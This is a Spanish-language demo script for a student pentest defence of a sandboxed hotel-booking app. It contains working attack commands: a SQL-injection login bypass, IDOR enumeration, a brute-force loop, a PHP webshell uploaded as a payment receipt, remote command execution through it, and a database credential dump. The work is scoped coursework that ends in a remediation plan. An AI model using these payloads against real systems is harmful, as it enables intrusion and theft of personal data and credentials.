# Guion de la demostración en vivo — Room 404

**Curso:** ITI-922, Seguridad de TI II · **Pareja:** Roiner Durán · Brandon Campos Méndez
**Entrega / defensa:** 9 de diciembre de 2026
**Duración objetivo:** ~18–20 min de demo + preguntas. Mitad y mitad.

> Este es el guion compartido. **Parte A la expone Roiner, Parte B la expone Brandon.**
> Cada uno demuestra una cadena de ataque completa e independiente y uno de los dos
> hallazgos **críticos**, para dejar claro el mensaje central: *hay más de un camino para
> comprometer la aplicación*.

---

## 0. Antes de empezar (los dos, 10 min antes)

**Checklist de preparación:**

- [ ] `vagrant up` y la caja respondiendo; `https://room404.iti922.tusandbox.com` abre en el navegador.
- [ ] Estado de datos fresco (si se corrió RCE/uploads antes: `vagrant destroy -f && vagrant up`).
- [ ] **OWASP ZAP 2.17.1 abierto** con el proxy en 8080 y el navegador apuntando a ZAP
      (para mostrar el historial de peticiones capturadas — evidencia obligatoria).
- [ ] Terminal grande y legible (fuente ampliada), en la carpeta de trabajo.
- [ ] **Carpeta `evidencias/screenshots/` abierta en paralelo** como respaldo: si algo falla en
      vivo, se muestra la captura correspondiente sin perder el hilo.
- [ ] Cuenta de bajo privilegio lista. Generar las cookies del usuario normal una sola vez:
      ```bash
      curl -skc cookies_user1.txt -X POST https://room404.iti922.tusandbox.com/login.php \
        --data-urlencode "email=testuno@example.com" --data-urlencode "password=<clave del test>"
      ```
- [ ] Ambos PDF (`informes/informe_tecnico.pdf`, `informes/informe_ejecutivo.pdf`) abiertos por si
      el profe pide ver una ficha o la matriz.

**Regla de oro de la demo:** si un comando en vivo falla, no insistir más de 15 s → mostrar la
captura de respaldo, explicar el hallazgo y seguir. El contenido ya está probado y documentado.

**Reparto y tiempos (orientativo):**

| Bloque | Expone | Hallazgos | Tiempo |
|---|---|---|---|
| Introducción | Roiner | Objetivo, alcance, metodología (PTES + WSTG) | 2 min |
| **Parte A — Acceso y datos** | **Roiner** | V-03, **V-01 (crítico)**, V-02 | 6–7 min |
| **Parte B — Cuentas, negocio y servidor** | **Brandon** | V-04, V-05, **V-06 (crítico)**, V-07 | 7–8 min |
| Cierre | Brandon | Matriz de riesgo, semáforo, plan de remediación | 2 min |

---

## Introducción — Roiner (2 min)

> "Auditamos en **caja negra** la aplicación de reservas Room 404, solo desde su URL pública, sin
> código fuente. Seguimos **PTES** y la **OWASP WSTG v4.2**, y clasificamos los hallazgos con el
> **OWASP Top 10:2025** y **CVSS v3.1**. Encontramos **7 vulnerabilidades confirmadas** en 6
> categorías: **2 críticas, 2 altas y 3 medias**. Hoy mostramos dos cadenas de ataque
> independientes que terminan, cada una, en compromiso. Yo demuestro la primera; Brandon la segunda."

Mostrar brevemente en ZAP el **mapa del sitio** capturado (recon real).

---

## PARTE A — ROINER · "De fuera, sin credenciales, hasta los datos de los huéspedes"

### A.1 · V-03 — Reconocimiento y mala configuración  ·  _Medio (5.3) · A02:2025_

**Narración:** "Primero, qué nos dice el servidor sin siquiera autenticarnos."

```bash
curl -skI https://room404.iti922.tusandbox.com/ \
  | grep -iE 'server|x-powered-by|set-cookie|strict-transport|content-security|x-frame|x-content'
```

**Señalar:** `X-Powered-By: PHP/8.4.27` (fuga de versión), la cookie `PHPSESSID` **sin `HttpOnly`
ni `Secure`** y con 30 días de vida, y la **ausencia** de HSTS, CSP, X-Frame-Options, X-Content-Type-Options.
**Respaldo:** `recon_headers_01.png`, `misconfig_headers_01.png`. **Ficha:** informe técnico §7, V-03.

### A.2 · V-01 — Inyección SQL en el login → admin  ·  _CRÍTICO (9.8) · A05:2025_

**Narración:** "El login concatena la entrada en la consulta. Entro como administrador **sin contraseña**."

Preferir el **navegador** (más visual): en `login.php`, campo **email** escribir
`' OR '1'='1' -- -`, contraseña cualquiera → entra como **Administrador** y aparece el panel `admin/`.

Respaldo en terminal si se prefiere:
```bash
curl -sk -i -X POST https://room404.iti922.tusandbox.com/login.php \
  --data-urlencode "email=' OR '1'='1' -- -" --data-urlencode "password=x" | head -n 20
```
**Señalar:** `HTTP/2 302` → `Location: index.php` + cookie de sesión; en el navegador, **"Hola,
Administrador"** y acceso a `admin/index.php`. **Respaldo:** `login_sqli_01.png`, `login_sqli_admin_01.png`.
**Ficha:** §7, V-01. (Mencionar: lo capturamos y repetimos con ZAP.)

### A.3 · V-02 — IDOR en `ver_reserva.php` → PII ajena  ·  _Medio (6.5) · A01:2025_

**Narración:** "Ahora como **usuario normal sin reservas**, leo las reservas de otros cambiando un número."

```bash
curl -sk -b cookies_user1.txt "https://room404.iti922.tusandbox.com/ver_reserva.php?id=1" \
  | sed 's/<[^>]*>//g' | grep -iE 'cliente|mail|hotel|pagada'
```
(o correr el PoC `evidencias/poc_scripts/idor_reservas_room404.py` que enumera `id=1,2,3…`)

**Señalar:** aparece **Ana Cliente · ana@mail.cr · Hotel Arenal View** — datos que no son del atacante.
**Respaldo:** `idor_ver_reserva_01.png`, `idor_ver_reserva_02.png`. **Ficha:** §7, V-02.

**Cierre de la Parte A:** "Con esto, un externo sin cuenta llega a admin (V-01) y un usuario común
accede a datos personales de todos (V-02). Te dejo con la segunda cadena, Brandon."

---

## PARTE B — BRANDON · "De una cuenta gratuita al control total del servidor"

### B.1 · V-04 — Fallos de autenticación  ·  _Alto (7.5) · A07:2025_

**Narración:** "El login no se defiende de la fuerza bruta y el registro acepta claves triviales."

```bash
# 10 intentos fallidos contra una cuenta válida: ningún bloqueo
for i in $(seq 1 10); do curl -s -o /dev/null -w "%{http_code}\n" -X POST \
  https://room404.iti922.tusandbox.com/login.php \
  --data-urlencode "email=ana@mail.cr" --data-urlencode "password=incorrecta$i"; done
```
```bash
# el registro acepta la contraseña "123"
curl -s -o /dev/null -w "%{http_code}\n" -X POST \
  https://room404.iti922.tusandbox.com/registro.php \
  --data-urlencode "nombre=Debil" --data-urlencode "email=debil$RANDOM@example.com" \
  --data-urlencode "password=123"
```
**Señalar:** 10× `200` sin penalización; registro `302` (cuenta creada con clave trivial).
**Respaldo:** `auth_bruteforce_01.png`, `auth_weakpass_01.png`. **Ficha:** §7, V-04.

### B.2 · V-05 — Lógica de negocio: reserva "pagada" sin pagar  ·  _Medio (6.5) · A06:2025_

**Narración:** "Como cliente común confirmo una reserva **sin pagar** y queda como 'pagada'."

En el **navegador** (autenticado como usuario normal): reservar una habitación → opción
**"Confirmar sin pagar"** adjuntando cualquier archivo como comprobante → ir a **Mis reservas**:
la reserva aparece en estado **"pagada"**. **Respaldo:** `a04_reserva_pagada_01.png`. **Ficha:** §7, V-05.

### B.3 · V-06 — Subida de archivo → RCE  ·  _CRÍTICO (9.9) · A06:2025_

**Narración:** "Ese mismo 'comprobante' acepta un `.php` y el servidor lo **ejecuta**: control del servidor."

```bash
# 1) webshell mínima
printf '<?php system($_GET["c"]); ?>' > shell.php

# 2) subirla como comprobante en una reserva (ajustar nombres de campo si difieren)
curl -sk -b cookies_user1.txt -X POST https://room404.iti922.tusandbox.com/reservar.php \
  -F "habitacion_id=1" -F "fecha_entrada=2026-12-20" -F "fecha_salida=2026-12-22" -F "comprobante=@shell.php;type=application/x-php"

# 3) ejecutar comandos en el servidor
curl -sk "https://room404.iti922.tusandbox.com/uploads/shell.php?c=id"
```
**Señalar:** la respuesta imprime **`uid=33(www-data) gid=33(www-data)`** → ejecución remota de código.
**Respaldo:** `rce_upload_01.png`, `rce_exec_01.png`, `postexp_id_01.png`. **Ficha:** §7, V-06.

> **Justificar el 9.9 si preguntan:** el `Scope: Changed` (S:C) refleja que el webshell salta del
> contexto de la aplicación al del sistema operativo (usuario `www-data`); `PR:L` porque basta una
> cuenta gratuita. Eso lo lleva por encima del 9.8 de la SQLi.

### B.4 · V-07 — Contraseñas en MD5 (post-explotación)  ·  _Alto (7.5) · A04:2025_

**Narración:** "Con RCE leo la base de datos: las contraseñas están en **MD5 sin sal**."

```bash
# volcar usuarios (credenciales de BD room404/room404, halladas en config)
curl -sk "https://room404.iti922.tusandbox.com/uploads/shell.php?c=mysql%20-uroom404%20-proom404%20room404%20-e%20%22select%20email,password,rol%20from%20usuarios%22"
# demostrar lo trivial que es: el hash de 'admin'
echo -n admin | md5sum
```
**Señalar:** `admin@room404.cr` guarda `MD5('admin')`, `ana@mail.cr` / `luis@mail.cr` = `MD5('1234')`;
el `md5sum` coincide al instante → se recuperan en segundos. **Respaldo:** `a02_md5_dump_01.png`. **Ficha:** §7, V-07.

**Limpieza (hacerla en vivo, demuestra respeto del alcance):**
```bash
curl -sk "https://room404.iti922.tusandbox.com/uploads/shell.php?c=rm%20/var/www/html/uploads/shell.php"
```
"Eliminamos la webshell tras la prueba; **toda** la post-explotación fue **dentro del contenedor** de
Room 404, sin tocar el host ni otras apps."

---

## Cierre — Brandon (2 min)

Mostrar del **informe ejecutivo** (PDF):
- **Semáforo en ROJO** y gráfico de severidad (**2 críticos / 2 altos / 3 medios**).
- **Matriz de riesgo 5×5** (R1–R5): R2 (acceso admin) y R1 (control del servidor) en zona crítica.
- **Plan priorizado:** (1) desactivar ejecución de PHP en `/uploads/` + validar tipo → corta V-06;
  (2) **consultas preparadas** en el login → corta V-01. "Con solo esos dos, Room 404 sale del rojo."

> "La postura es **crítica** pero las correcciones de mayor impacto son de **bajo costo**. La
> recomendación: no operar con datos reales hasta corregir los dos hallazgos críticos."

---

## Preguntas probables y respuestas (repasar los dos)

| Pregunta | Respuesta corta |
|---|---|
| ¿Por qué OWASP **2025** y no 2021? | La edición 2025 reordena categorías; usamos la vigente y mapeamos cada hallazgo (p. ej. Inyección pasó a A05, Config. incorrecta a A02). |
| ¿Por qué V-06 = **9.9** y no 9.8? | `Scope: Changed`: el webshell escapa del contexto de la app al SO. `PR:L` por requerir cuenta. |
| Si V-02 expone PII, ¿por qué **Media**? | **Severidad técnica** CVSS = 6.5 (sin impacto a integridad/disponibilidad, S:U, PR:L). El **riesgo de negocio** sí es alto; por eso lo separamos en el ejecutivo (matriz). |
| ¿Por qué MD5 es grave? | Rápido y sin sal → roto; lo demostramos con `md5sum`. Correcto: `password_hash()` (bcrypt/argon2). |
| ¿Descartaron **falsos positivos**? | Sí, pruebas negativas documentadas: `hotel.php?id` y `ver_reserva.php?id` no inyectables (cast a entero), `index.php?q` parametrizado, panel `admin/` protegido sin sesión. |
| ¿Respetaron el **alcance**? | Sí: sin DoS, sin salir del contenedor, sin tocar el proxy/SO/otras apps; webshell eliminada; sin material del Proyecto 1. |
| ¿Qué arreglar **primero**? | V-06 y V-01 (críticos, esfuerzo bajo). Ver plan §10.2 del técnico. |

## Plan B si la caja no levanta
Correr toda la demo **sobre las capturas** de `evidencias/screenshots/` y el **historial de ZAP**
(sesión exportada en `evidencias/burp_zap/`), siguiendo este mismo orden. El relato no cambia.
